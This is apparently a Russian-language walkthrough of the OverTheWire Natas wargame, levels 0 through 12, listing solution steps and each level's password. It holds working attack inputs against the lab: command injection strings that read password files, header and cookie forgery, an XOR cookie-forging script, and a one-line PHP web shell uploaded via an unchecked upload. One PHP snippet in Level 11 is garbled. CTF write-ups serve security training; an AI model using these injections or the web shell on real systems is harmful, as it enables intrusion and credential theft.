# Natas_OwerTheWire
## Level 0
- `Ctrl + U`  просмотр исходного кода страницы
- Password: `scfWG6qNEIdzqVyfRwEGXyNUfFZkZeQ7`
## Level 1
- `Ctrl + U`  просмотр исходного кода страницы
- Password: `vsDOxoXyq3wckCP1ZmTZ71ngIA606odB`
## Level 2
- В исходном коде находим `/files`
- Переходим по пути `/files`
- Password: `K30JrSRHzjxq3paUQuwozY4MNvmNFyhI`
## Level 3
- Переходим в `/robots.txt`
- Далее находим `/s3cr3t/`
- Переходим по этому пути и находим пароль
- Password: `JDrPnuZAKyl6MkiqQGFIddrqpvgOASth`
## Level 4
- Сервер проверяет `Referer`
- Подменяем `Referer` на разрешённый сайт
- Password: `e4z2Noy3oqwPJUWzJH0dseN67Cn1sy2M`
## Level 5
- Подменяем cookie
- Password: `7mhjtShJAcld2NYbKHEadnhEwRn2P8VT`
## Level 6
- Смотрим исходный код
- Видим переменную `secret`
- `Ctrl + U` переходим по `.html`
- Находим:
```
includes/secret.inc
```
- Переходим по этому пути
- Получаем secret:
```
FOEIUWGHFEEUHOFUOIU
```
- Вставляем найденный secret в страницу входа
- Получаем пароль:
```
B1szg95UcTnrzwnF3i3TzYHlyYh8iBV0
```
## Level 7
- Смотрим страницу через `Ctrl + U`
- Находим подсказку:
```
/etc/natas_webpass/natas8
```
- Переходим по параметру:
```
page=/etc/natas_webpass/natas8
```
- Находим пароль:
```
ugXL95KQmUAJJj6bMezOlBNDyI9Imwkc
```
## Level 8
Получаем код:
```
$encodedSecret = "3d3d516343746d4d6d6c315669563362";

function encodeSecret($secret) {
    return bin2hex(strrev(base64_encode($secret)));
}

if(array_key_exists("submit", $_POST)) {
    if(encodeSecret($_POST['secret']) == $encodedSecret) {
    print "Access granted. The password for natas9 is <censored>";
    } else {
    print "Wrong secret";
    }
}
```
Сначала декодируем это из hex, потом разворачиваем и декодируем из base64.
### 1. Hex ASCII
```
echo "3d3d516343746d4d6d6c315669563362" | xxd -r -p
```
Получаем:
```text
==QcCtmMml1ViV3b
```
### 2. Разворачиваем строку
```
echo "==QcCtmMml1ViV3b" | rev
```
Получаем:
```text
b3ViV1lmMmtCcQ==
```
### 3. Base64 decode
```
echo "b3ViV1lmMmtCcQ==" | base64 -d
```
Получаем:
```
oubWYf2kBq
```
Вставляем полученное значение в форму.
- Password:
```
UdxmI27dTaXmnd1rxKQTfws6jihTdcQ9
```
## Level 9
Переходим по ссылке.
Находим такой код:
```
<?
$key = "";
if(array_key_exists("needle", $_REQUEST)) {
    $key = $_REQUEST["needle"];
}
if($key != "") {
    passthru("grep -i $key dictionary.txt");
}
?>
```
Наш ввод вставляется прямо в команду `grep` и выполняется на сервере.
Следовательно, можно ввести целую команду:
```
; cat /etc/natas_webpass/natas10
```
После этого получаем пароль:
```
EgjlkzB6E8LJyf2Obt4q7q4ewt5ZWSNv
```
- Vulnerability: **Command Injection**
## Level 10
При попытке ввести:
```
; cat /etc/natas_webpass/natas11
```
получаем сообщение об ошибке:
```
preg_match(): Allocation of JIT memory failed, PCRE JIT will be disabled. This is likely caused by security restrictions. Either grant PHP permission to allocate executable memory, or set pcre.jit=0 in /var/www/natas/natas10/index.php on line 31
```
Пробуем перейти по пути:
```
/var/www/natas/natas10/index.php
```
но это безуспешно.
Понимаем, что нам нужно заменить `;`, используя URL-кодировку с выносом на новую строку:
```
%0a
```
Используем:
```
%0acat /etc/natas_webpass/natas11
```
Получаем пароль:
```
VUMQDmuITOEHzhviLE5V0VG9cPMQkyxd
```
- Vulnerability: **Command Injection / Filter Bypass**
## Level 11
Получаем код:
```
$defaultdata = array(
    "showpassword"=>"no",
    "bgcolor"=>"#ffffff"
);
$tempdata = json_decode(xor_encrypt(base64_decode($_COOKIE["data"])), true);
```
Нашим открытым текстом является строка:
```
{"showpassword":"no","bgcolor":"#ffffff"}
```
в формате JSON.
Наша cookie:
```
EGAgHwQ1IxYYMSQYGSZxTUksPFVHYDEQCC0%2FGBlgaVVIJDURDSQ1VRY%3D
```
Пишем код на PHP для получения ключа:
```
<?php
$cookie = base64_decode("EGAgHwQ1IxYYMSQYGSZxTUksPFVHYDEQCC0/GBlgaVVIJDURDSQ1VRY=");
function xor_encrypt($in) {
    $cipher = json_encode(array("showpassword
"no", "bgcolor"=>"#ffffff"));
    $text = $in;
    $key = '';
    for($i=0; $i<strlen($text); $i++) {
        $key .= $text[$i] ^ $cipher[$i % strlen($cipher)];
    }
    return $key;
}
echo xor_encrypt($cookie);
echo "\n";
```
Получаем ключ:
```
kBSw
```
Снова пишем код на PHP:
```
<?php
$data=array(
    "showpassword"=>"yes",
    "bgcolor"=>"#ffffff"
);
function xor_encrypt($in) {
    $key = 'kBSw';
    $text = $in;
    $outText = '';
    for($i=0; $i<strlen($text); $i++) {
        $outText .= $text[$i] ^ $key[$i % strlen($key)];
    }
    return $outText;
}
print base64_encode(xor_encrypt(json_encode($data)));
print "\n";
```
Здесь код шифрует JSON-строку с помощью ключа, который мы получили, и выводит cookie в формате Base64.
Вот наша cookie:
```
EGAgHwQ1IxYYMSQYGSZxTUk7NgRJbnEVDCE8GwQwcU1JYTURDSQ1EUk/
```
В браузере в консоли пишем:
```
document.cookie = "data=EGAgHwQ1IxYYMSQYGSZxTUk7NgRJbnEVDCE8GwQwcU1JYTURDSQ1EUk/; path=/";
```
Перезагружаем страницу и получаем пароль:
```
EAGkE8uzFTxeoTT2mMst9Xy7PX6guEng
```
- Vulnerability: **Weak XOR encryption / Known-Plaintext Attack**"=>
## Level 12
На страничке входа можно загрузить любой файл, ибо не происходит никакой валидации, только меняется расширение на `.jpg`, что мы можем исправить в консоли разработчика ещё до загрузки файла.
Загружаем наш файл с получением shell на PHP:
```
<?php echo shell_exec($_GET['e'].' 2>&1'); ?>
```
После этого отправляем его, но ничего не происходит, потому что от нас ожидается параметр `e`, то есть: `.php?e=ls`
Как мы знаем, все пароли у нас хранятся в: `/etc/natas_webpass/natas13`
Поэтому с использованием URL-кодировки пишем команду для прочтения этого файла: `cat%20/etc/natas_webpass/natas13`
Получаем наш пароль:
```
g8ba0olAzaSJuyS4gnmbdVVigAICLG1k
```
- Vulnerability: **Unrestricted File Upload / Command Injection**
- Password: `g8ba0olAzaSJuyS4gnmbdVVigAICLG1k`
